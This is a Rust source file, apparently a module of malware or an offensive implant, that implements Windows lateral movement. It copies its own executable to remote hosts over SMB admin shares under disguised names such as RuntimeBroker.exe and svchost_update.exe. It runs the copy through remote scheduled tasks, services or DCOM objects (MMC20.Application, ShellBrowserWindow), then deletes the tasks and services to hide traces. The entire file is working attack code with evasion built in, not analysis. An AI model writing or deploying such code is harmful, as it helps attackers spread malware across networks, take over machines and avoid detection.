use crate::utils::win32;

/// SMB copy using current session credentials
pub fn smb_copy(local_path: &str, target_host: &str, remote_path: &str) -> bool {
    let unc = format!("\\\\{}\\{}", target_host, remote_path);
    if std::fs::copy(local_path, &unc).is_ok() {
        return true;
    }
    let share = format!("\\\\{}", target_host);
    let _ = win32::run_hidden("net", &["use", &share, "/persistent:no"]);
    let result = std::fs::copy(local_path, &unc).is_ok();
    let _ = win32::run_hidden("net", &["use", &share, "/delete", "/yes"]);
    result
}

/// SMB copy with explicit credentials
pub fn smb_copy_auth(
    local_path: &str,
    target: &str,
    remote_path: &str,
    user: &str,
    pass: &str,
) -> bool {
    let share = format!("\\\\{}\\C$", target);
    let _ = win32::run_hidden("net", &[
        "use", &share, pass,
        &format!("/user:{}", user),
        "/persistent:no",
    ]);
    let unc = format!("\\\\{}\\{}", target, remote_path);
    let result = std::fs::copy(local_path, &unc).is_ok();
    let _ = win32::run_hidden("net", &["use", &share, "/delete", "/yes"]);
    result
}

/// Deploy and execute via scheduled task (standard lateral movement)
pub fn deploy_and_execute(target: &str, user: &str, pass: &str) -> bool {
    let local_exe = std::env::current_exe().unwrap_or_default();
    let remote_path = "C$\\Windows\\Temp\\RuntimeBroker.exe";
    
    if !smb_copy_auth(&local_exe.to_string_lossy(), target, remote_path, user, pass) {
        return false;
    }
    
    // Use a random task name
    let task = format!("WinRuntime{}", rand::random::<u16>());
    let exe = "C:\\Windows\\Temp\\RuntimeBroker.exe";
    
    let _ = win32::run_hidden("schtasks", &[
        "/create", "/s", target, "/u", user, "/p", pass,
        "/tn", &task, "/tr", exe,
        "/sc", "once", "/st", "00:00", "/f", "/rl", "highest",
    ]);
    let _ = win32::run_hidden("schtasks", &[
        "/run", "/s", target, "/u", user, "/p", pass, "/tn", &task,
    ]);
    
    let t = target.to_string();
    let task_clone = task.clone();
    std::thread::spawn(move || {
        std::thread::sleep(std::time::Duration::from_secs(30));
        let _ = win32::run_hidden("schtasks", &["/delete", "/s", &t, "/tn", &task_clone, "/f"]);
    });
    
    true
}

/// Deploy and execute via SCM (Service Control Manager) — stealthier than schtasks
pub fn deploy_via_service(target: &str, user: &str, pass: &str) -> bool {
    let local_exe = std::env::current_exe().unwrap_or_default();
    let remote_path = "C$\\Windows\\Temp\\svchost_update.exe";
    
    if !smb_copy_auth(&local_exe.to_string_lossy(), target, remote_path, user, pass) {
        return false;
    }
    
    let svc_name = format!("WinUpdate{}", rand::random::<u16>());
    let exe_path = "C:\\Windows\\Temp\\svchost_update.exe";
    
    // Create remote service
    let _ = win32::run_hidden("sc", &[
        &format!("\\\\{}", target), "create", &svc_name,
        &format!("binpath= {}", exe_path),
        "type=", "own", "start=", "demand",
    ]);
    
    // Start the service
    let _ = win32::run_hidden("sc", &[
        &format!("\\\\{}", target), "start", &svc_name,
    ]);
    
    // Cleanup after 30 seconds
    let t = target.to_string();
    let svc = svc_name.clone();
    std::thread::spawn(move || {
        std::thread::sleep(std::time::Duration::from_secs(30));
        let _ = win32::run_hidden("sc", &[&format!("\\\\{}", t), "delete", &svc]);
    });
    
    true
}

/// DCOM lateral movement via MMC20.Application
/// Uses COM to execute commands remotely without creating services or tasks
pub fn dcom_exec(target: &str, command: &str) -> bool {
    let script = format!(
        "$com = [activator]::CreateInstance([type]::GetTypeFromProgID('MMC20.Application', '{}')); \
         $com.Document.ActiveView.ExecuteShellCommand('cmd.exe', '', '/c {}', '7')",
        target.replace('\'', "''"),
        command.replace('\'', "''")
    );
    
    win32::run_powershell(&script)
}

/// DCOM lateral movement via ShellBrowserWindow
/// Alternative DCOM object for environments where MMC20 is blocked
pub fn dcom_shellbrowser_exec(target: &str, command: &str) -> bool {
    let script = format!(
        "$com = [activator]::CreateInstance([type]::GetTypeFromCLSID(\
         'C08AFD90-F2A1-11D1-8455-00A0C91F3880', '{}')); \
         $com.Document.Application.ShellExecute('cmd.exe', '/c {}', 'C:\\Windows\\System32', $null, 0)",
        target.replace('\'', "''"),
        command.replace('\'', "''")
    );
    
    win32::run_powershell(&script)
}
